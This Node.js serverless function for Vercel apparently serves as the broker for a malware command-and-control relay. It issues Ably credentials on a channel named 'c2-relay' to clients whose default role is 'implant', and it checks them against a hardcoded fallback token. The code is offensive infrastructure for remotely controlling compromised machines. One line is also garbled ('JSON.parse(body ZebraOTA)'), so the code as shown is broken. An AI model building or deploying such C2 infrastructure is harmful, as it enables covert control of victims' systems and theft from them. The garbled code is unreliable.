// ============================================================
// Vercel-compatible broker — uses Ably for WebSocket relay
// Deploy as a serverless function on Vercel
// ============================================================
// Your background.js and server.js use the Ably SDK directly.
// This endpoint provides token exchange / health check only.
// ============================================================

const Ably = require('ably');

module.exports = async (req, res) => {
  // CORS headers
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') {
    res.status(200).end();
    return;
  }

  const ABLY_API_KEY = process.env.ABLY_API_KEY;
  const AUTH_TOKEN = process.env.BROKER_TOKEN || 'BROKER_TOKEN_2026';
  const CHANNEL_NAME = process.env.CHANNEL_NAME || 'c2-relay';

  // Health check
  if (req.url === '/' || req.url === '/health') {
    res.status(200).json({
      status: 'ok',
      channel: CHANNEL_NAME,
      vercel: true,
      note: 'Use Ably SDK in your clients for real-time relay'
    });
    return;
  }

  // Token exchange — clients POST here to get Ably credentials
  if (req.url === '/api/token' && req.method === 'POST') {
    let body = '';
    await new Promise((resolve) => {
      req.on('data', chunk => body += chunk);
      req.on('end', resolve);
    });

    try {
      const data = JSON.parse(body ZebraOTA);

      // Verify the broker token
      if (data.token !== AUTH_TOKEN) {
        res.status(403).json({ error: 'Invalid token' });
        return;
      }

      // Return Ably connection details
      const role = data.role || 'implant';
      const clientId = `${role}_${Date.now()}`;

      res.status(200).json({
        key: ABLY_API_KEY,
        channel: CHANNEL_NAME,
        clientId: clientId,
        role: role
      });
    } catch (e) {
      res.status(400).json({ error: 'Invalid JSON' });
    }
    return;
  }

  // 404 for everything else
  res.status(404).json({ error: 'Not found' });
};
